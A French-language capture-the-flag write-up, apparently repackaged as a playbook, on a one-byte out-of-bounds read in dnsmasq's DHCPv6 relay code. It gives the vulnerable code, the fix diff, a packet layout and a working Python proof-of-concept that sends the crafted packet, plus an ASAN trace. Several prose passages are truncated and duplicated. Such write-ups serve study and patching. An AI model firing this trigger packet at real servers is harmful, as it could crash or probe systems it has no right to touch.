# VULN#002 — dnsmasq DHCPv6 relay

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-87F8EDCFF5AF51E8`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/vuln-research/vuln002-dnsmasq.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/vuln-research/vuln002-dnsmasq.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Le challenge VULN#002 expose un relais DHCPv6 implémenté au-dessus de dnsmasq. Le tarball source fourni n'est pas la release 2.93 officielle, mais un snapshot git intermédiaire situé entre la révision c8168e8 et son correctif immédiat 0597828, committé 49 minutes plus tard par Dejan Alvadzijevic. La vraie faille n'est *pas* CVE-2026-4892 (overflow CLID dans helper.c) sur laquelle j'ai perdu du temps, mais une lecture hors-borne de 1 octet dans dhcp6_maybe_relay() (src/rfc3315.c) : la variable msg_type = *inbuff est lue *avant* la vérification if (sz < 38) return 0, et un paquet RELAY-FORW contenant une option OPTION6_RELAY_MSG (code 9) de longueur nulle positionnée en fin de buffer déclenche

## Concept

Le challenge VULN#002 expose un relais DHCPv6 implémenté au-dessus de dnsmasq. Le tarball source fourni n'est pas la release 2.93 officielle, mais un snapshot git intermédiaire situé entre la révision c8168e8 et son correctif immédiat 0597828, committé 49 minutes plus tard par Dejan Alvadzijevic. La vraie faille n'est *pas* CVE-2026-4892 (overflow CLID dans helper.c) sur laquelle j'ai perdu du temps, mais une lecture hors-borne de 1 octet dans dhcp6_maybe_relay() (src/rfc3315.c) : la variable msg_type = *inbuff est lue *avant* la vérification if (sz < 38) return 0, et un paquet RELAY-FORW contenant une option OPTION6_RELAY_MSG (code 9) de longueur nulle positionnée en fin de buffer déclenche

## Objective

Reproduce the documented solution for VULN#002 — dnsmasq DHCPv6 relay and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 04 · Code vulnérable — `dhcp6_maybe_relay()` — read avant check
- 04 · Code vulnérable — `dhcp6_maybe_relay()` — read avant check (command 2)
- 05 · Mécanisme — Arbre d'appels & déclenchement de l'OOB
- 06 · Construction — Layout du paquet déclencheur (4096 octets)

## Tools

python, strings, file, git

## Phases

### analysis: 04 · Code vulnérable — `dhcp6_maybe_relay()` — read avant check

La faille réside dans la fonction dhcp6_maybe_relay() de src/rfc3315.c, qui est l'entrée du chemin de traitement des messages *RELAY-FORW* (type 12) et *RELAY-REPL* (type 13). Voici le code vulnérable, au commit c8168e8 : Le correctif (commit 0597828) déplace la vérification de taille AVANT la lecture, et ajoute un opt6_first() pour le pointeur d'options initial : ▲ Note technique — Une *seconde* lecture OOB existe encore dans la version corrigée : la boucle opt6_next() sur une option qui arrive

```c
static int dhcp6_maybe_relay(struct state *state, unsigned char *inbuff, size_t sz,
                             struct in6_addr *client_addr, time_t now)
{
  uint8_t *end = inbuff + sz;
  uint8_t *opts = inbuff + 34;
  int msg_type = *inbuff;          // ← read SANS check sz >= 4
  unsigned char *outmsgtypep;
  uint8_t *opt;
  struct dhcp_vendor *vendor;

  /* if not an encapsulated relayed message, just do the stuff */
  if (msg_type != DHCP6RELAYFORW) {
    ...
  }

  /* must have at least msg_type+hopcount+link_address+peer_address+minimal size option
     which is               1   +    1   +    16      +     16     + 2 + 2 = 38 */
  if (sz < 38)               // ← check trop tard : *inbuff déjà lu
    return 0;
  ...
  // Boucle d'options : iterate, et pour OPTION6_RELAY_MSG (9),
  // on appelle dhcp6_maybe_relay() récursivement avec le contenu interne.
  if (!dhcp6_maybe_relay(state, opt6_ptr(opt, 0), opt6_len(opt), client_addr, now))
    return 0;
}
```

### analysis: 04 · Code vulnérable — `dhcp6_maybe_relay()` — read avant check (command 2)

La faille réside dans la fonction dhcp6_maybe_relay() de src/rfc3315.c, qui est l'entrée du chemin de traitement des messages *RELAY-FORW* (type 12) et *RELAY-REPL* (type 13). Voici le code vulnérable, au commit c8168e8 : Le correctif (commit 0597828) déplace la vérification de taille AVANT la lecture, et ajoute un opt6_first() pour le pointeur d'options initial : ▲ Note technique — Une *seconde* lecture OOB existe encore dans la version corrigée : la boucle opt6_next() sur une option qui arrive

Documented artifact:
+  if (sz < 4)
+    return 0;
+  msg_type = *inbuff;
   ...
-  uint8_t *opts = inbuff + 34;
+  /* use opt6_first() for initial option pointer */
+  uint8_t *opts = opt6_first(inbuff + 4, end);

### analysis: 05 · Mécanisme — Arbre d'appels & déclenchement de l'OOB

Le scénario d'exploitation est le suivant : un paquet *RELAY-FORW* de 4096 octets contient deux options — une option filler (n'importe quel code) qui occupe l'espace, puis une option OPTION6_RELAY_MSG (code 9) de longueur 0 positionnée pile à l'offset 4092, c'est-à-dire que ses 4 octets d'en-tête occupent les positions 4092 à 4095 (la toute fin du buffer). Lorsque la fonction dhcp6_maybe_relay() itère les options et tombe sur cette option 9, elle récurse avec opt6_ptr(opt, 0) = inbuff + 4096 et

Documented artifact:
1  │ dhcp6_reply(... sz = 4096, ...)
   │     Entrée principale du traitement DHCPv6 côté serveur. Reçoit le paquet brut de 4096 octets.
   ↓
   │ dhcp6_maybe_relay(state, inbuff, sz = 4096, ...)
   │     msg_type = *inbuff = 0x0c (RELAY-FORW). sz >= 38 ✓. Itère les options à partir de inbuff+34.
   ↓
   │ opt6_find → trouve OPTION6_RELAY_MSG (code 9, len = 0) à l'offset 4092
   │     Option localisée pile à la fin du buffer. opt6_ptr(opt, 0) = inbuff + 4096. opt6_len(opt) = 0.
   ↓
   │ dhcp6_maybe_relay(state, inbuff + 4096, sz = 0, ...)              ← VULN
   │     Récursion avec sz = 0. La vérification "if (sz < 38) return 0" est APRÈS le read.
   ↓
   │ msg_type = *inbuff   →   READ 1 BYTE @ inbuff+4096                  ← OOB!
   │     ASAN : heap-buffer-overflow READ of 1 byte at 0x...

### analysis: 06 · Construction — Layout du paquet déclencheur (4096 octets)

La construction du paquet est purement arithmétique. Le paquet doit faire *exactement* 4096 octets (sinon : bad length si >, ou no effect si <). La structure RELAY-FORW impose un header de 34 octets (1 octet type + 1 octet hop count + 16 octets link-address + 16 octets peer-address). Les 4062 octets restants accueillent des options DHCPv6. On place : (a) Une option *filler* de 4054 octets de données (n'importe quel code ; on utilise le code 2 = OPTION6_SERVER_ID pour rester dans la norme). Cette

Documented artifact:
┌───────┬────────────────────────────────────────┬──────────────┬─────┐
│ HDR   │ FILLER · option code=2, len=4054        │ RELAY_MSG    │ OOB │
│ 34 B  │ 4058 bytes 'C'                          │ code=9, len=0│     │
└───────┴────────────────────────────────────────┴──────────────┴─────┘
0       34                                       4092          4096  ↑
│                                                                  READ
└── Header RELAY-FORW (type=0x0c, hop, link-addr, peer-addr)       by msg_type = *inbuff

### analysis: 06 · Construction — Layout du paquet déclencheur (4096 octets) (command 2)

La construction du paquet est purement arithmétique. Le paquet doit faire *exactement* 4096 octets (sinon : bad length si >, ou no effect si <). La structure RELAY-FORW impose un header de 34 octets (1 octet type + 1 octet hop count + 16 octets link-address + 16 octets peer-address). Les 4062 octets restants accueillent des options DHCPv6. On place : (a) Une option *filler* de 4054 octets de données (n'importe quel code ; on utilise le code 2 = OPTION6_SERVER_ID pour rester dans la norme). Cette

Documented artifact:
0c 00                       // type=12 (RELAY-FORW), hop_count=0
00 00 00 00 00 00 00 00     // link-address = :: (16 bytes)
00 00 00 00 00 00 00 00
00 00 00 00 00 00 00 00     // peer-address  = :: (16 bytes)
00 00 00 00 00 00 00 00

### exploitation: 07 · Exploitation — PoC Python & réponse du serveur

Le script d'exploitation est volontairement minimal — 30 lignes Python suffisent. La seule subtilité est l'assertion finale sur la taille exacte du paquet, qui garantit qu'on touche le bord du buffer ASAN : Le wrapper répond instantanément (pas de timeout 3 secondes comme pour no effect) — la détection ASAN se produit côté dnsmasq *pendant* la parsing, avant même que le paquet n'arrive en traitement applicatif. La réponse est sans ambiguïté : Le wrapper expose directement le flag en réponse — pa

```python
import socket, struct

HOST, PORT = "{target_ip}", 7026

# Construction du paquet RELAY-FORW de 4096 octets
pkt = bytearray()
pkt += b"\x0c\x00"                       # RELAY-FORW, hop 0
pkt += b"\x00" * 16                      # link-address = ::
pkt += b"\x00" * 16                      # peer-address  = ::
pkt += struct.pack(">HH", 2, 4054)       # option type=2, len=4054 (filler)
pkt += b"C" * 4054                       # 4054 octets de remplissage
pkt += struct.pack(">HH", 9, 0)          # OPTION6_RELAY_MSG, len=0 ← trigger

assert len(pkt) == 4096, f"taille: {len(pkt)}"   # doit être EXACTE

# Framing TCP : 4 octets big-endian + payload
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(15)
s.connect((HOST, PORT))
s.send(struct.pack(">I", len(pkt)) + bytes(pkt))

print(s.recv(8192).decode("utf-8", "replace"))
s.close()
```

### exploitation: 07 · Exploitation — PoC Python & réponse du serveur (command 2)

Le script d'exploitation est volontairement minimal — 30 lignes Python suffisent. La seule subtilité est l'assertion finale sur la taille exacte du paquet, qui garantit qu'on touche le bord du buffer ASAN : Le wrapper répond instantanément (pas de timeout 3 secondes comme pour no effect) — la détection ASAN se produit côté dnsmasq *pendant* la parsing, avant même que le paquet n'arrive en traitement applicatif. La réponse est sans ambiguïté : Le wrapper expose directement le flag en réponse — pa

```bash
python3 exploit.py
status: confirmed
FLAG: <REDACTED_FLAG>
```

### analysis: 08 · Correctif — Le patch 0597828

Le correctif applique le patron standard « check-before-read » : on s'assure d'abord que le buffer contient au moins 4 octets (l'espace nécessaire pour lire le champ msg_type), *puis* on déréférence le pointeur. Le diff complet du commit 0597828 : Deux changements : la vérification sz < 4 arrive maintenant *avant* le msg_type = *inbuff, et le pointeur d'options initial passe par une fonction helper opt6_first() qui valide proprement la borne. Ce patron est universel : toute lecture d'un champ is

Documented artifact:
static int dhcp6_maybe_relay(...)
 {
   uint8_t *end = inbuff + sz;
-  uint8_t *opts = inbuff + 34;
-  int msg_type = *inbuff;
   ...
+  if (sz < 4)
+    return 0;
+  int msg_type = *inbuff;
+  uint8_t *opts = opt6_first(inbuff + 4, end);
   ...
 }

### analysis: 10 · Reproduction — Locale sous ASAN

Pour reproduire le crash sans toucher la cible distante, on peut récupérer le commit vulnérable et le compiler avec AddressSanitizer : Le crash ASAN attendu ressemble à : La stack trace est révélatrice : dhcp6_maybe_relay s'appelle lui-même (lignes #0 et #1 — c'est la récursion), après être entré par dhcp6_reply (ligne #2). Le read de size 1 à l'adresse 0x...21a0 tombe *exactement* à l'octet 0 après la fin de la région allouée de 4096 octets ([0x...11a0, 0x...21a0)), ce qui confirme l'arithmétiq

```bash
# 1. Récupérer le commit vulnérable exact
git clone https://thekelleys.org.uk/git/dnsmasq.git /tmp/dnsmasq
cd /tmp/dnsmasq
git checkout c8168e8

# 2. Build avec ASAN
make CFLAGS="-O1 -g -fsanitize=address" \
     LDFLAGS="-fsanitize=address"

# 3. Lancer dans un netns avec conf DHCPv6 minimaliste sur lo
unshare -rn ./run_local2.sh ./src/dnsmasq zero4096.bin
```

**Expected:** return 0 court-circuite la récursion avant le read.

### analysis: 10 · Reproduction — Locale sous ASAN (command 2)

Pour reproduire le crash sans toucher la cible distante, on peut récupérer le commit vulnérable et le compiler avec AddressSanitizer : Le crash ASAN attendu ressemble à : La stack trace est révélatrice : dhcp6_maybe_relay s'appelle lui-même (lignes #0 et #1 — c'est la récursion), après être entré par dhcp6_reply (ligne #2). Le read de size 1 à l'adresse 0x...21a0 tombe *exactement* à l'octet 0 après la fin de la région allouée de 4096 octets ([0x...11a0, 0x...21a0)), ce qui confirme l'arithmétiq

Documented artifact:
=================================================================
==12345==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x6020000021a0
READ of size 1 at 0x6020000021a0 thread T0
    #0 0x4c1a8b in dhcp6_maybe_relay src/rfc3315.c:115
    #1 0x4c1a8b in dhcp6_maybe_relay src/rfc3315.c:255
    #2 0x4c2c10 in dhcp6_reply      src/rfc3315.c:103
    #3 0x4c2c10 in dhcp6_reply      src/rfc3315.c:103
0x6020000021a0 is located 0 bytes to the right of 4096-byte region [0x6020000011a0,0x6020000021a0)
allocated by thread T0 here:
    #0 0x4a2b80 in malloc
    #1 0x4c1f01 in safe_malloc src/dnsmasq.c:549
SUMMARY: AddressSanitizer: heap-buffer-overflow src/rfc3315.c:115 in dhcp6_maybe_relay

**Expected:** return 0 court-circuite la récursion avant le read.

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/vuln-research/vuln002-dnsmasq.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/vuln-research/vuln002-dnsmasq.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
